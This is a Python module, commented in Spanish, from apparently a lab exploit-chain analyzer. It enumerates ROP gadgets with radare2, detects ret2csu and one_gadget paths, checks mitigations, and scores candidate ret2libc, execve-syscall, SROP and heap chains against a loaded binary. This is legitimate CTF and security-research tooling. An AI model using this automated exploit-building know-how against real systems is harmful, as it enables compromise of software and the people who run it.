"""Exploit Chain Analyzer: analiza el binario del laboratorio y representa las cadenas de
explotacion potenciales, desde la vulnerabilidad inicial hasta el objetivo de ejecucion.

Todo el analisis es GROUNDED en el binario cargado:
- primitivas a partir de checksec + sinks (control de RIP por overflow, pivote de RSP);
- gadgets reales enumerados con radare2 (`/Rj`), clasificados por registros que fijan, registros
  que destruyen (clobber), stack delta y efectos secundarios;
- cadenas candidatas (ret2win / ret2libc system / execve por syscall; SROP; ret2csu; ret2dlresolve;
  canary-bypass; format-string; y las familias de heap: tcache-poison/dup, UAF, write-what-where,
  house-of-force/spirit/einherjar/botcake, largebin attack y tcache-stashing-unlink) con sus
  requisitos, y deteccion automatica de cadenas INCOMPATIBLES con la explicacion de por que fallan;
- puntuacion TECNICA (propiedades objetivas: numero de gadgets, requisitos incumplidos,
  mitigaciones que bloquean, conflictos de clobber). No es una recomendacion para atacar.

La simulacion/verificacion real (opcional, verify=True) reutiliza el sandbox de autopoc/autorop
(--network none). Todo queda restringido al binario y entorno de laboratorio cargados por el usuario.
"""
from __future__ import annotations

import os
import re as _re_mod
from dataclasses import dataclass, field
from typing import List, Optional

# parsing de desensamblado r2 para ret2csu: la primera direccion `0x...` de la linea (r2 antepone
# un prefijo de grafico que puede ser ASCII `|` o caracteres de caja Unicode `│┌└├`); el mnemonico
# se extrae descartando los tokens de bytes hex que siguen a la direccion.
_re_csu_addr = _re_mod.compile(r"(0x[0-9a-fA-F]+)\b")

# registros de argumentos SysV x86-64 (orden de llamada) + los relevantes para syscalls
_ARG_REGS = ["rdi", "rsi", "rdx", "rcx", "r8", "r9"]
# x86-32 Linux: los argumentos de SYSCALL van en ebx, ecx, edx, esi, edi, ebp (no en la pila como
# las llamadas de funcion cdecl). execve es el syscall 11 (no 59) y se invoca con `int 0x80`.
_ARG_REGS_32 = ["ebx", "ecx", "edx", "esi", "edi", "ebp"]
_SYS_EXECVE = 0x3b
_SYS_EXECVE_32 = 0x0b


def _is32(arch_or_bits) -> bool:
    """True si es x86 de 32 bits. Acepta la cadena arch ('x86_32') o un entero de bits."""
    if isinstance(arch_or_bits, int):
        return arch_or_bits == 32
    return str(arch_or_bits or "").strip().endswith("32")


def _arg_regs(bits: int) -> List[str]:
    return _ARG_REGS_32 if bits == 32 else _ARG_REGS


def _acc(bits: int) -> str:
    """Registro acumulador para el numero de syscall (eax en 32b, rax en 64b)."""
    return "eax" if bits == 32 else "rax"

# tipos de opcode que rompen un gadget limpio si aparecen antes del terminador
_BRANCHY = {"cjmp", "jmp", "ujmp", "call", "ucall", "rcall", "ccall", "invalid", "ill"}
# tipos que solo mueven datos sin efecto colateral sorpresa
_BENIGN = {"pop", "ret", "nop", "mov", "syscall", "leave", "xor", "push"}


@dataclass
class Gadget:
    addr: int = 0
    insns: List[str] = field(default_factory=list)
    sets: List[str] = field(default_factory=list)       # regs cargados desde el stack (pop reg)
    clobbers: List[str] = field(default_factory=list)   # otros regs escritos
    stack_delta: int = 0                                 # bytes que consume del stack (incl. ret)
    kind: str = "other"                                  # pop|syscall|pivot|ret|write|move|other
    side_effects: str = ""
    mem_write: str = ""                                  # "mov [dst], src" (write-what-where)
    moves: List[str] = field(default_factory=list)       # "rdi<-rax" (mov reg,reg: fija reg sin pop)

    @property
    def text(self) -> str:
        return "; ".join(self.insns)


@dataclass
class ChainStep:
    kind: str = "gadget"       # vuln|primitive|control|gadget|target
    label: str = ""
    detail: str = ""
    addr: Optional[int] = None
    regs: dict = field(default_factory=dict)   # estado de registros que la cadena FIJA tras el paso
    stack: str = ""
    constraints: str = ""


@dataclass
class ExploitChain:
    name: str = ""
    target: str = ""
    steps: List[ChainStep] = field(default_factory=list)
    requirements: List[str] = field(default_factory=list)
    regs_needed: List[str] = field(default_factory=list)
    gadgets_used: List[int] = field(default_factory=list)
    constraints: List[str] = field(default_factory=list)
    mitigations: List[str] = field(default_factory=list)
    break_points: List[str] = field(default_factory=list)
    feasible: bool = False
    unmet_requirements: int = 0                 # requisitos [X] (para decidir si INTENTAR verificar)
    score: int = 0
    score_detail: dict = field(default_factory=dict)
    sim_result: str = "no simulada"
    verified: bool = False                     # probado por ejecucion en sandbox
    proof: dict = field(default_factory=dict)  # {strategy, offset, base, win, marker, output}


@dataclass
class ChainAnalysis:
    arch: str = "x86_64"
    lang: str = "es"
    primitives: List[str] = field(default_factory=list)
    control: dict = field(default_factory=dict)   # {RIP, RSP_pivot, regs:[...]}
    target: str = ""
    gadgets: List[Gadget] = field(default_factory=list)
    arsenal: dict = field(default_factory=dict)   # resumen tecnico del arsenal ROP disponible
    chains: List[ExploitChain] = field(default_factory=list)
    graph: dict = field(default_factory=dict)
    note: str = ""
    # False solo cuando el binario NO es del formato al que aplica este analizador (ELF/glibc,
    # Linux x86). Distinto de `ok`/chains vacio: un ELF sin gadgets tambien tiene chains=[], pero
    # SI aplica (solo que no hay nada que construir); un PE de Windows nunca aplica, sea cual sea
    # su superficie, porque tcache/GOT/execve/'/bin/sh' no existen ahi.
    applicable: bool = True

    @property
    def ok(self) -> bool:
        return bool(self.chains)


def _classify(raw: dict) -> Optional[Gadget]:
    """Convierte un gadget crudo de r2 (/Rj) en un Gadget clasificado. Devuelve None si no es
    utilizable (ramas/llamadas intermedias o terminador no valido)."""
    ops = raw.get("opcodes", [])
    if not ops:
        return None
    last = ops[-1]
    lt = last.get("type", "")
    _last_op = last.get("opcode", "") or ""
    # terminadores validos: ret, syscall, e `int 0x80` (syscall de 32-bit; r2 lo tipa 'swi'/'int')
    if lt not in ("ret", "syscall") and "ret" not in _last_op and "int 0x80" not in _last_op:
        return None
    sets, clobbers, side, moves = [], [], [], []
    mem_write = ""
    pop_count = 0
    extra_delta = 0                         # bytes de add/sub rsp|esp (absolutos, no por palabra)
    _GPR = {"rax", "rbx", "rcx", "rdx", "rsi", "rdi", "rbp", "rsp",
            "r8", "r9", "r10", "r11", "r12", "r13", "r14", "r15",
            "eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"}
    _REG32 = {"eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"}
    for op in ops[:-1]:
        t = op.get("type", "")
        txt = (op.get("opcode", "") or "").strip()
        if t in _BRANCHY:
            return None                      # gadget sucio: no utilizable
        parts = txt.replace(",", " ").split()
        mn = parts[0] if parts else ""
        # operandos separados por coma (preserva el especificador de tamano: "qword [rdi]")
        operands = [o.strip() for o in txt[len(mn):].split(",")] if len(parts) > 1 else []
        lhs = operands[0] if operands else ""
        rhs = operands[1] if len(operands) > 1 else ""
        lhs_reg = lhs.split()[-1] if lhs else ""      # ultimo token: el registro base, sin tamano
        rhs_reg = rhs.split()[-1] if rhs else ""
        if mn == "pop" and len(parts) >= 2:
            reg = parts[1]
            sets.append(reg)
            pop_count += 1
        elif mn in ("add", "sub") and len(parts) >= 3 and parts[1] in ("rsp", "esp"):
            try:
                delta = int(parts[2], 0)
                extra_delta += delta if mn == "add" else -delta
            except ValueError:
                pass
            side.append(txt)
        elif mn in ("mov", "movq") and "[" in lhs:
            # write-what-where: mov [dst], src  (escribe memoria controlada)
            mem_write = txt
            side.append(txt)
        elif mn == "mov" and lhs_reg in _GPR and rhs_reg in _GPR and "[" not in rhs:
            # mov regA, regB: fija regA desde otro registro (util cuando no hay `pop regA`)
            moves.append(f"{lhs_reg}<-{rhs_reg}")
            clobbers.append(lhs_reg)
        elif mn == "xchg" and ("rsp" in (lhs, rhs) or "esp" in (lhs, rhs)):
            side.append(f"{txt}: pivote de stack (xchg con el puntero de pila)")
        elif mn in ("mov", "xor", "lea", "add", "sub", "inc", "dec", "and", "or") \
                and lhs_reg in _GPR and "[" not in lhs:
            clobbers.append(lhs_reg)
        elif mn == "leave":
            side.append("leave (rsp<-rbp; pop rbp): pivote de stack")
        elif t not in _BENIGN:
            side.append(txt)
    # ancho de palabra: si TODOS los registros popeados son de 32 bits, la pila usa slots de 4B
    # (x86-32); si no, 8B (x86-64). Determina el stack delta real.
    word = 4 if (sets and all(r in _REG32 for r in sets)) else 8
    stack_delta = (pop_count + (1 if lt == "ret" else 0)) * word + extra_delta
    kind = "ret"
    joined = " ".join((o.get("opcode", "") or "") for o in ops)
    if "syscall" in joined or "int 0x80" in joined:
        kind = "syscall"
    elif ("leave" in joined
          or any(("pop rsp" in (o.get("opcode", "") or "") or "pop esp" in (o.get("opcode", "") or ""))
                 for o in ops)
          or any("xchg" in (o.get("opcode", "") or "")
                 and ("rsp" in (o.get("opcode", "") or "") or "esp" in (o.get("opcode", "") or ""))
                 for o in ops)):
        kind = "pivot"
    elif sets:
        kind = "pop"
    elif mem_write:
        kind = "write"
    elif moves:
        kind = "move"
    # la direccion del gadget es la de su PRIMERA instruccion (la que va en la pila del ROP),
    # no el `retaddr` (que apunta al ret final). r2 usa la clave "offset" en cada opcode.
    entry = ops[0].get("offset", ops[0].get("addr", raw.get("retaddr", 0)))
    return Gadget(addr=entry,
                  insns=[o.get("opcode", "") for o in ops],
                  sets=sets, clobbers=[c for c in clobbers if c not in sets],
                  stack_delta=stack_delta, kind=kind, side_effects="; ".join(side),
                  mem_write=mem_write, moves=moves)


def _parse_csu(disasm: str) -> Optional[dict]:
    """Detecta los dos gadgets universales de __libc_csu_init en texto desensamblado (r2 `pdf`).

    ret2csu encadena:
      gadget1 (epilogo pop): `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`
               -> carga rbx/rbp/r12/r13/r14/r15 desde la pila;
      gadget2 (mov + call): `mov rdx, r15; mov rsi, r14; mov edi, r13d; call [r12+rbx*8]`
               -> copia r15->rdx, r14->rsi, r13d->edi y llama a [r12+rbx*8].
    Con ambos se controlan rdi/rsi/rdx y la llamada sin necesitar `pop rsi`/`pop rdx` directos.
    Devuelve {gadget1, gadget2, note} o None. Solo detecta presencia (grounded); no verifica."""
    if not disasm:
        return None
    rows = []
    for line in disasm.splitlines():
        line = line.strip()
        # r2 pd: "│ 0x004011aa      4c89fa    mov rdx, r15"  -> 1a direccion + texto del mnemonico
        m = _re_csu_addr.search(line)
        if not m:
            continue
        addr = int(m.group(1), 16)
        # tras la direccion van los bytes hex (tokens hex de longitud par) y luego el mnemonico;
        # descartamos los tokens de bytes para quedarnos con el mnemonico y sus operandos.
        toks = line[m.end():].strip().split()
        k = 0
        while k < len(toks) and len(toks[k]) % 2 == 0 and len(toks[k]) >= 2 \
                and all(c in "0123456789abcdefABCDEF" for c in toks[k]):
            k += 1
        mnem = " ".join(toks[k:]).strip().lower()
        if mnem:
            rows.append((addr, mnem))
    if not rows:
        return None
    g1 = g2 = None
    # gadget2: "mov rdx, r15/r14" seguido (<=4 insns) de un "call" con r12 o rbx
    for i, (addr, txt) in enumerate(rows):
        if txt.startswith("mov rdx") and ("r15" in txt or "r14" in txt or "r13" in txt):
            window = rows[i:i + 6]
            if any(t.startswith("call") and ("r12" in t or "rbx" in t) for _, t in window):
                g2 = addr
                break
    # gadget1: "pop rbx" cuyo tramo hasta "ret" son solo pops e incluye r12..r15
    for i, (addr, txt) in enumerate(rows):
        if txt.startswith("pop rbx"):
            seq, j = [], i
            while j < len(rows):
                t = rows[j][1]
                if t.startswith("pop "):
                    seq.append(t.split()[1])
                    j += 1
                    continue
                if t == "ret" or t.startswith("ret"):
                    break
                seq = []       # algo que no es pop/ret rompe el gadget limpio
                break
            if {"r12", "r13", "r14", "r15"}.issubset(set(seq)):
                g1 = addr
                break
    if g1 is None and g2 is None:
        return None
    return {"gadget1": (hex(g1) if g1 is not None else None),
            "gadget2": (hex(g2) if g2 is not None else None),
            "complete": g1 is not None and g2 is not None,
            "note": "ret2csu: gadgets universales de __libc_csu_init para fijar rdi/rsi/rdx y "
                    "llamar [r12+rbx*8] sin pop directos (gadgets detectados; la cadena se verifica "
                    "por ejecucion con verify=True)"}


def _detect_ret2csu(binary: str) -> Optional[dict]:
    """Localiza __libc_csu_init con r2 y extrae los gadgets ret2csu. Best-effort; None si no hay r2
    o el binario no tiene ese init (gcc >= 2.34 suele no incluirlo).

    IMPORTANTE: comprobar primero que el simbolo EXISTE. Si no, `pdf @ sym.__libc_csu_init`
    resuelve el flag ausente a 0 y r2 intenta desensamblar/analizar desde la direccion 0, lo que
    puede colgarse o tardar minutos. `is~` solo lista simbolos (barato) y no desensambla.

    Ademas (mismo bug real que reachability._sink_callsites, ver su fix): incluso con el simbolo
    confirmado presente, `r.cmd()` sin timeout puede colgar el pipeline por otras razones de r2
    -- cada llamada pasa por r2session.cmd_timeout() en vez del `r.cmd()` crudo."""
    try:
        from ..oracles.r2session import cmd_timeout as _cmd_timeout, get as _r2get
        if _r2get(binary) is None:
            return None
        syms = _cmd_timeout(binary, "is~__libc_csu_init", 20.0) or ""
        if "__libc_csu_init" not in syms:
            return None
        for sym in ("sym.__libc_csu_init", "__libc_csu_init"):
            # `pd` (linear) in case the function's `ret` splits the view -- gadget2 lives AFTER the
            # gadget1 `ret`, which `pdf` would not include.
            dis = _cmd_timeout(binary, f"pd 48 @ {sym}", 30.0) or ""
            if dis:
                res = _parse_csu(dis)
                if res:
                    return res
    except Exception:
        return None
    return None


def _find_csu_gadgets(binary: str) -> Optional[dict]:
    """Localiza los dos gadgets ret2csu en un binario via los simbolos tipicos que los contienen
    (__libc_csu_init o un bloque de gadgets dedicado), sin disparar un analisis completo (aaa/aflj),
    que es lento. El verificador hace su propia busqueda por bytes; esto es para la deteccion.

    Mismo bug real que reachability._sink_callsites: cada r.cmd() pasa por cmd_timeout() en vez
    del `r.cmd()` crudo."""
    try:
        from ..oracles.r2session import cmd_timeout as _cmd_timeout, get as _r2get
        if _r2get(binary) is None:
            return None
        syms = _cmd_timeout(binary, "is~__libc_csu_init,gadget_block", 20.0) or ""   # cheap existence check (no disasm)
        for base, sym in (("__libc_csu_init", "sym.__libc_csu_init"), ("gadget_block", "sym.gadget_block")):
            if base not in syms:
                continue                        # avoid `pd @ 0` (hang) when the symbol is absent
            dis = _cmd_timeout(binary, f"pd 48 @ {sym}", 30.0) or ""
            res = _parse_csu(dis) if dis else None
            if res and res.get("complete"):
                return res
    except Exception:
        return None
    return None


def _execve_arsenal_notes(missing_args: List[str], arsenal: dict) -> List[tuple]:
    """Vias alternativas para la cadena execve-por-syscall a partir del arsenal detectado.
    Devuelve una lista de (texto_es, texto_en). Pura (sin r2) para poder testearla."""
    notes = []
    csu = (arsenal or {}).get("ret2csu")
    if missing_args and csu and csu.get("complete"):
        pops = "`/`pop ".join(missing_args)
        notes.append((
            f"faltan `pop {pops}` directos, pero hay ret2csu "
            f"(__libc_csu_init g1={csu.get('gadget1')} g2={csu.get('gadget2')}): fija rdx<-r15, "
            "rsi<-r14, edi<-r13d via los gadgets universales -> via alternativa sin esos pops",
            f"no direct `pop {pops}`, but ret2csu is available "
            f"(__libc_csu_init g1={csu.get('gadget1')} g2={csu.get('gadget2')}): sets rdx<-r15, "
            "rsi<-r14, edi<-r13d via the universal gadgets -> alternative path without those pops"))
    og = (arsenal or {}).get("one_gadget")
    if og and og.get("available") and og.get("count"):
        offs = ", ".join(og.get("offsets") or [])
        notes.append((
            f"atajo: {og['count']} one_gadget(s) en la libc estatica embebida ({offs}); "
            "un solo salto lanza shell si se cumplen sus precondiciones de registros",
            f"shortcut: {og['count']} one_gadget(s) in the embedded static libc ({offs}); "
            "a single jump spawns a shell if its register preconditions hold"))
    return notes


def _detect_one_gadget(binary: str, f: dict) -> Optional[dict]:
    """Integra one_gadget en el arsenal para binarios ESTATICOS (la libc va embebida, asi que los
    magic gadgets viven en el propio target). Para un binario dinamico se omite aqui: hace falta la
    ruta de la libc (disponible via la herramienta `one_gadget` / el flujo autolibc). Caller-supplied:
    si la gema no esta instalada, devuelve un degradado honesto con la pista de instalacion."""
    if f.get("static") is not True:
        return None            # dinamico: la libc no esta en el target; se resuelve en autolibc
    try:
        from .callertools import one_gadget as _og
    except Exception:
        return None
    r = _og(binary)
    if not r.get("ok"):
        # degradado honesto: la herramienta no esta -> lo decimos con la pista de instalacion
        return {"available": False, "note": r.get("note") or "one_gadget no disponible",
                "hint": r.get("hint")}
    pie = f.get("pie") is True
    return {"available": True, "count": r.get("count", 0), "offsets": r.get("gadgets", []),
            "pie": pie,
            "note": ("offsets relativos a la base de carga (PIE activo: suma la base filtrada)"
                     if pie else
                     "binario estatico sin PIE: estos son direcciones ABSOLUTAS usables directamente"),
            "constraints": "cada magic gadget tiene precondiciones de registros; se validan por "
                           "ejecucion (el verificador ret2libc/autolibc las filtra)"}


def _best_for(gadgets: List[Gadget], reg: str) -> Optional[Gadget]:
    """El mejor gadget para fijar `reg`: el que hace `pop reg` con menos ruido (menos clobber,
    menor stack delta, sin efectos secundarios)."""
    cands = [g for g in gadgets if reg in g.sets]
    if not cands:
        return None
    return sorted(cands, key=lambda g: (len(g.clobbers), bool(g.side_effects), g.stack_delta,
                                        len(g.sets)))[0]


def _build_arsenal(gadgets: List[Gadget], bits: int = 64) -> dict:
    """Resumen tecnico del arsenal ROP: mejor gadget para cada rol clave (arg regs, syscall,
    pivote, write-what-where, movimientos reg-a-reg). Objetivo: que el razonamiento ROP quede
    reflejado explicitamente en el informe, no solo enterrado en las cadenas. Arch-aware: en 32b
    los registros de syscall son ebx/ecx/edx/eax y el syscall es `int 0x80`."""
    def _g(g):
        return {"addr": hex(g.addr), "text": g.text, "delta": g.stack_delta,
                "clobbers": g.clobbers}
    aregs = _arg_regs(bits)
    acc = _acc(bits)
    arsenal: dict = {"arg_regs": {}, "syscall": None, "pivot": None, "write": None, "moves": [],
               "bits": bits}
    for reg in aregs + [acc]:
        g = _best_for(gadgets, reg)
        if g:
            arsenal["arg_regs"][reg] = _g(g)
    g_sys = next((g for g in gadgets if g.kind == "syscall"), None)
    if g_sys:
        arsenal["syscall"] = _g(g_sys)
    # pivote: el de menor ruido
    pivots = [g for g in gadgets if g.kind == "pivot"]
    if pivots:
        arsenal["pivot"] = _g(sorted(pivots, key=lambda g: (len(g.clobbers), g.stack_delta))[0])
    writes = [g for g in gadgets if g.mem_write]
    if writes:
        w = sorted(writes, key=lambda g: (len(g.clobbers), g.stack_delta))[0]
        arsenal["write"] = {**_g(w), "mem_write": w.mem_write}
    for g in gadgets:
        for mv in g.moves:
            arsenal["moves"].append({"move": mv, "addr": hex(g.addr), "text": g.text})
    arsenal["moves"] = arsenal["moves"][:12]
    # cobertura execve-por-syscall: los 3 primeros arg regs + acumulador + el gadget de syscall
    # (rdi/rsi/rdx/rax+syscall en 64b; ebx/ecx/edx/eax+int0x80 en 32b)
    need = aregs[:3] + [acc]
    have = [r for r in need if r in arsenal["arg_regs"]]
    arsenal["execve_coverage"] = {"have": have, "need": need,
                                  "syscall": arsenal["syscall"] is not None,
                                  "complete": len(have) == len(need) and arsenal["syscall"] is not None}
    arsenal["total_gadgets"] = len(gadgets)
    return arsenal


def _full_arsenal(binary: str, gadgets: List[Gadget], f: dict) -> dict:
    """Arsenal base (_build_arsenal) enriquecido con las tecnicas que requieren el binario:
    ret2csu (gadgets universales de __libc_csu_init) y one_gadget (magic gadgets de libc estatica
    embebida). Compartido por analyze_chains y analyze_arsenal."""
    arsenal = _build_arsenal(gadgets, bits=(32 if _is32(f.get("arch")) else 64))
    try:
        # prefer the generalized finder (covers __libc_csu_init AND dedicated gadget blocks),
        # falling back to the symbol-gated detector.
        csu = _find_csu_gadgets(binary) or _detect_ret2csu(binary)
        if csu:
            arsenal["ret2csu"] = csu
    except Exception:
        pass
    try:
        og = _detect_one_gadget(binary, f)
        if og:
            arsenal["one_gadget"] = og
    except Exception:
        pass
    return arsenal


def _enum_gadgets(binary: str, bits: int = 64) -> List[Gadget]:
    """Enumera y clasifica gadgets reales del binario con radare2 (`/Rj`). Busca patrones utiles
    para control de registros de argumentos, syscall y pivote. Arch-aware: en 32b busca pops de
    ebx/ecx/edx/eax e `int 0x80`; en 64b, rdi/rsi/rdx/rax y `syscall`. Best-effort; [] si no hay r2."""
    out: List[Gadget] = []
    seen = set()
    # Cross-engagement cache (ROADMAP v0.5): the same gadget scan on byte-identical content
    # (a repeated challenge binary, or a different target that statically embeds the same
    # libc/musl .text) is a wasted ~100s+ re-scan of the exact same bytes -- skip it entirely
    # on a cache hit. Keyed by content hash, never by path, so a false hit is impossible.
    _chash = None
    try:
        from ..config import Config
        from ..store.gadget_cache import content_hash as _content_hash, load_gadgets, save_gadgets
        _chash = _content_hash(binary)
        cached = load_gadgets(Config().db_path(), _chash)
        if cached is not None:
            return [Gadget(**g) for g in cached]
    except Exception:
        pass
    try:
        import json
        import time as _time
        from ..oracles.r2session import get as _r2get
        r = _r2get(binary)
        if r is None:
            return out
        # Each `/Rj <pat>` is a full ROP scan of .text; on a big STATIC binary (~800KB) that is
        # ~6s EACH, so ~17 patterns = ~110s -- which alone blew the per-binary budget before any
        # exploit was even attempted. Order the patterns by usefulness (arg regs + syscall first,
        # the ones ret2libc/execve chains actually need) and stop scanning once a wall-clock
        # budget is spent: the gadget list is best-effort (the verifiers find their own gadgets
        # via pwntools), so fewer-but-the-useful-ones under time pressure is the right trade.
        budget_s = float(os.environ.get("BINORACLE_GADGET_BUDGET", "40") or 40)
        # ESSENTIAL gadgets are the ones the execve-syscall and ret2libc chains REQUIRE (SysV arg
        # regs rdi/rsi/rdx, rax for the syscall number, and the syscall itself). These are scanned
        # UNCONDITIONALLY -- never dropped by the budget -- so a slow/loaded host can't leave a
        # required gadget unfound and silently skip verification. Previously all six arg-reg scans
        # (incl. rcx/r8/r9, which no chain needs) ran before `syscall`, so under load the 40s budget
        # was spent before `syscall` was ever scanned -> unmet_requirements=1 -> "no simulada".
        aregs = _arg_regs(bits)
        acc = _acc(bits)
        if bits == 32:
            # x86-32: syscall args en ebx/ecx/edx, numero en eax, invocacion `int 0x80`
            essential = ["pop " + r for r in aregs[:3]] + ["pop " + acc, "int 0x80"]
            optional = (["pop " + r for r in aregs[3:]]            # esi,edi,ebp
                        + ["syscall", "leave"]                      # syscall (raro en 32b) / pivote
                        + ["pop ebx", "pop ebp", "pop esp"]
                        + ["mov dword", "xchg"])                    # write-what-where / xchg-esp pivot
        else:
            essential = ["pop " + reg for reg in aregs[:3]] + ["pop " + acc, "syscall"]  # rdi,rsi,rdx,rax,syscall
            optional = (["pop " + reg for reg in aregs[3:]]        # rcx,r8,r9: extra arg regs (6+ arg calls)
                        + ["int 0x80", "leave"]                     # 32-bit syscall / stack pivot
                        + ["pop " + reg for reg in ("rbx", "rbp", "rsp")]
                        + ["mov qword", "mov dword", "xchg"])       # write-what-where / xchg-rsp pivot
        deadline = _time.time() + budget_s
        for pat in essential + optional:
            if pat not in essential and _time.time() > deadline:
                break                                             # budget bounds only the OPTIONAL tail
            try:
                raws = json.loads(r.cmd(f"/Rj {pat}") or "[]")
            except Exception:
                raws = []
            for raw in raws[:40]:
                g = _classify(raw)
                if g and g.addr not in seen:
                    seen.add(g.addr)
                    out.append(g)
    except Exception:
        return out
    if _chash is not None:
        try:
            from dataclasses import asdict
            from ..config import Config
            from ..store.gadget_cache import save_gadgets
            save_gadgets(Config().db_path(), _chash, bits, [asdict(g) for g in out])
        except Exception:
            pass
    return out


def _facts(binary: str, reg=None) -> dict:
    """Hechos del binario: mitigaciones, win(), system(), /bin/sh, offset de control de RIP.
    Lee con r2 directo (r2pipe). El parametro `reg` se acepta por consistencia de firma con el
    resto de workflows pero no se usa aqui."""
    f = {"canary": None, "pie": None, "nx": None, "arch": "x86_64", "bintype": None,
         "win": None, "system": None, "binsh": None, "rip_offset": None,
         "puts": False, "leak_fn": None, "reenter": False, "heap_shell_ok": False,
         "wow_ok": False, "printf": False, "uaf_fnptr_ok": False, "tcache_dup_ok": False,
         "hof_ok": False, "hos_ok": False, "hoe_ok": False, "botcake_ok": False,
         "largebin_ok": False, "stash_ok": False, "hoc_ok": False, "unlink_ok": False,
         "fastdup_ok": False, "homind_ok": False, "fsop_ok": False,
         "static": None, "relro": None}
    try:
        import json
        import re as _re
        import time as _time
        from ..oracles.r2session import get as _r2get
        r = _r2get(binary)
        if r is not None:
            info = json.loads(r.cmd("ij") or "{}").get("bin", {})
            f["canary"] = info.get("canary")
            f["pie"] = info.get("pic")
            f["nx"] = info.get("nx")
            f["arch"] = f"{info.get('arch','x86')}_{info.get('bits',64)}"
            f["bintype"] = info.get("bintype")
            f["static"] = info.get("static")
            f["relro"] = info.get("relro")
            # limite de palabra (no letra ADYACENTE): sin el, "win" hacia match dentro de
            # "_unwind_resume" (el runtime de excepciones de C++/libgcc_s) -- confirmado con un
            # binario real que usa try/catch: se marcaba _Unwind_Resume como la funcion 'win()' del
            # reto, fabricando un objetivo de ret2win que no existe.
            _gift_re = _re.compile(r"(?<![a-z])(win|shell|backdoor|giveshell)(?![a-z])")
            fn_names = set()
            for fn in json.loads(r.cmd("aflj") or "[]"):
                nm = fn.get("name", "").lower()
                fn_names.add(nm)
                if f["win"] is None and _gift_re.search(nm):
                    f["win"] = fn.get("offset")
                if f["system"] is None and nm.endswith("system"):
                    f["system"] = fn.get("offset")
            # imports para la cadena de fuga (leak): puts/printf permiten filtrar una direccion de
            # libc. Nombres de import REALES via iij (no substring sobre un grep de texto: "puts" in
            # texto tambien matcheaba "fputs", marcando puts() como presente cuando solo hay fputs).
            imp_names = set()
            for imp in json.loads(r.cmd("iij") or "[]"):
                nm2 = (imp.get("name") or "").lower()
                imp_names.add(nm2.rsplit(".", 1)[-1] if "." in nm2 else nm2)
            f["puts"] = "puts" in imp_names
            f["printf"] = "printf" in imp_names
            f["leak_fn"] = "puts" if f["puts"] else ("printf" if f["printf"] else None)
            # punto de reentrada: coincidencia EXACTA de nombre de funcion, no substring de un grep
            # (antes, "main" in texto tambien matcheaba funciones como getdomainname/remainder_calc,
            # o simplemente el nombre de la propia consulta de grep repetido en la salida).
            f["reenter"] = bool(fn_names & {"main", "sym.main", "vuln", "sym.vuln"})
            # /bin/sh en strings. BUG previo: `izzj` devuelve una lista JSON directa ([{...}, ...]),
            # no {"strings": [...]}; `.get("strings", [])` sobre una lista lanza AttributeError,
            # silenciada por el except de todo el bloque -- asi que f["binsh"] NUNCA se establecia
            # para NINGUN binario, sistematicamente (no solo ropme_pie). Confirmado: ropme_pie SI
            # tiene "/bin/sh" real en .data (vaddr 0xb1030, viene de `char binsh[] = "/bin/sh";` en
            # el fuente), pero la cadena execve nunca lo veia disponible. Acepta ambos formatos.
            izz = json.loads(r.cmd("izzj") or "[]")
            izz_list = izz if isinstance(izz, list) else izz.get("strings", [])
            for s in izz_list:
                if (s.get("string", "") or "") == "/bin/sh":
                    f["binsh"] = s.get("vaddr"); break
            # BUG previo: `canary` (arriba, de `ij`) es un flag DEL BINARIO ENTERO. En un binario
            # estaticamente enlazado, __stack_chk_fail/stack-protector viaja siempre dentro de la
            # libc completa aunque NINGUNA funcion propia lo use -- r2 lo detecta como presente
            # por el simple hecho de estar ahi, marcando canary=True incluso cuando la funcion
            # vulnerable en si no comprueba nada. Confirmado en 4 binarios reales (ropme,
            # ropme_pie, srop, staticrop): sus fuentes dicen explicitamente "no canary" y su
            # vuln() no tiene ningun `fs:0x28`/__stack_chk_fail -- pero el flag binario-ancho
            # decia True en los 4, y _should_attempt_verify() bloqueaba SIEMPRE su verificacion
            # por ello. El chequeo real es la funcion vulnerable EN SI (por convencion "vuln" en
            # todos los samples de este proyecto), no "cualquier funcion que llame a read": en un
            # binario estatico decenas de funciones INTERNAS de la libc (fread, getline, el
            # buffering de FILE*...) tambien llaman a read() y CASI TODAS tienen canary (la
            # propia libc se compila con stack protector), asi que escanear por sink es
            # practicamente inutil ahi -- casi cualquier match da un falso "True".
            if f["canary"] is True:
                dis = ""
                if "sym.vuln" in fn_names or "vuln" in fn_names:
                    dis = r.cmd("pdf @ sym.vuln") or r.cmd("pdf @ vuln") or ""
                if not dis:
                    read_sinks = ("read", "gets", "fgets", "scanf", "isoc99_scanf", "recv", "fread", "gets_s")
                    # el simbolo puede llevar prefijo '.' (sym.imp.read) o '_' (sym.__read, comun
                    # en binarios estaticos): \b solo no basta, "_" es caracter de palabra en
                    # regex y no forma limite entre "__" y "read".
                    sink_re = _re.compile(r"call\s+\S*[._](?:" + "|".join(read_sinks) + r")\b")
                    # REGRESION encontrada en vivo (misma familia que autopoc._static_offset): sin
                    # cap, un binario estatico con "vuln"/"sym.vuln" ausente (convencion no usada)
                    # desensambla TODAS sus funciones (cientos/miles en un binario estatico) una a
                    # una buscando el sink -- minutos colgando el pipeline. Acota por cantidad y
                    # tiempo; si no se encuentra a tiempo, canary se queda en su valor binario-ancho
                    # (el conservador: asume que SI hay canary salvo prueba de lo contrario).
                    _t0 = _time.time()
                    for _i, fn in enumerate(json.loads(r.cmd("aflj") or "[]")):
                        if _i >= 400 or (_time.time() - _t0) > 20.0:
                            break
                        name = fn.get("name", "")
                        cand = r.cmd(f"pdf @ {name}") or ""
                        if sink_re.search(cand):
                            dis = cand
                            break
                if dis:
                    f["canary"] = ("fs:" in dis) or ("stack_chk" in dis)
    except Exception:
        pass
    # offset de control de RIP (reutiliza el detector estatico de autopoc)
    try:
        from .autopoc import _static_offset, find_win
        f["rip_offset"] = _static_offset(binary)
        if f["win"] is None:
            f["win"] = find_win(binary)
    except Exception:
        pass
    # aplicabilidad del driver de heap (tcache-UAF -> free@GOT=win): reutiliza el chequeo barato
    # de autoheap.py (simbolos win + free) en vez de duplicar la logica de elftools aqui.
    try:
        from .autoheap import _heap_shell_applicable
        f["heap_shell_ok"] = _heap_shell_applicable(binary)
    except Exception:
        pass
    # aplicabilidad del driver write-what-where (indice sin comprobar -> GOT=win): reutiliza el
    # chequeo barato de autowow.py (simbolos win + table).
    try:
        from .autowow import _wow_applicable
        f["wow_ok"] = _wow_applicable(binary)
    except Exception:
        pass
